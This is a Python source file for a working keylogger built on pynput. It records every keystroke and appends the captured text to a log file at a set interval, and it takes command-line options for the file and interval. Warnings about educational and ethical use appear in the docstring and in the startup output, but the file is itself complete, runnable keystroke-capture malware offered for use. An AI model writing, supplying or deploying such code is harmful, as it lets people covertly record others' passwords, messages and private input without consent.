import logging
import argparse
from pynput import keyboard
import threading
import time

logging.basicConfig(level=logging.INFO, format='[%(asctime)s] %(levelname)s: %(message)s')

class Keylogger:
    """
    A functional Keylogger implementation.
    This tool captures keystrokes and logs them to a specified file.

    WARNING: This tool is for educational and ethical hacking purposes ONLY.
    Unauthorized keylogging is illegal and can lead to severe legal consequences.
    Do not deploy or use this code on any system without explicit permission.
    The developer is not responsible for any misuse or damage caused by this software.
    """

    def __init__(self, log_file="keylog.txt", interval=10):
        self.log_file = log_file
        self.interval = interval
        self.log_buffer = []
        self.running = False
        logging.info(f"Keylogger initialized. Keystrokes will be logged to '{self.log_file}'.")

    def _on_press(self, key):
        try:
            char = key.char
        except AttributeError:
            char = str(key)

        self.log_buffer.append(char)

    def _on_release(self, key):
        if key == keyboard.Key.esc:
            self.running = False
            return False  # Stop listener

    def _write_log(self):
        if self.log_buffer:
            with open(self.log_file, "a") as f:
                f.write("".join(self.log_buffer))
            self.log_buffer = []

    def _log_writer_thread(self):
        while self.running:
            self._write_log()
            time.sleep(self.interval)

    def start_keylogger(self):
        logging.info("Starting keylogger...")
        self.running = True

        # Start a separate thread for writing logs to avoid blocking the key listener
        writer_thread = threading.Thread(target=self._log_writer_thread)
        writer_thread.daemon = True  # Allow the program to exit even if this thread is running
        writer_thread.start()

        with keyboard.Listener(on_press=self._on_press, on_release=self._on_release) as listener:
            listener.join()

        # Ensure any remaining buffer is written before exiting
        self._write_log()
        logging.info("Keylogger stopped.")

if __name__ == "__main__":
    # Legal Warning
    print("--------------------------------------------------------------------")
    print("WARNING: This tool is for educational and ethical hacking purposes ONLY.")
    print("Unauthorized keylogging is illegal and can lead to severe legal consequences.")
    print("Do not deploy or use this code on any system without explicit permission.")
    print("The developer is not responsible for any misuse or damage caused by this software.")
    print("--------------------------------------------------------------------\n")

    parser = argparse.ArgumentParser(description="Functional Keylogger.")
    parser.add_argument("--log_file", default="keylog.txt", help="File to log keystrokes to.")
    parser.add_argument("--interval", type=int, default=10, help="Interval in seconds to write logs to file.")

    args = parser.parse_args()

    try:
        keylogger = Keylogger(args.log_file, args.interval)
        keylogger.start_keylogger()
    except Exception as e:
        logging.error(f"An error occurred: {e}")